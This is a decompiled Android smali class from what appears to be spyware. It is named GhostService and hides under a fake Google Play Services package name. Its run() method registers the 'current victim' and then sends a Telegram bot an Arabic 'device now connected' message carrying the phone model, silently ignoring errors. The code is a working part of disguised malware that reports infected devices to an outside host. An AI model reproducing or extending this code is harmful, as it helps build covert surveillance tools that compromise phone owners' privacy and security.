.class Lcom/google/android/gms/services/GhostService$22;
.super Ljava/lang/Object;
.source "GhostService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/GhostService;->startTimedStages()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/google/android/gms/services/GhostService;


# direct methods
.method constructor <init>(Lcom/google/android/gms/services/GhostService;)V
    .locals 0

    .prologue
    .line 1019
    iput-object p1, p0, Lcom/google/android/gms/services/GhostService$22;->this$0:Lcom/google/android/gms/services/GhostService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 2

    .prologue
    .line 1023
    :try_start_0
    invoke-static {}, Lcom/google/android/gms/services/Features;->registerCurrentVictim()V

    .line 1024
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u2705 *[ SYSTEM ]* \u0627\u0644\u062c\u0647\u0627\u0632 \u0645\u062a\u0635\u0644 \u0627\u0644\u0622\u0646: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v1, Landroid/os/Build;->MODEL:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 1026
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method
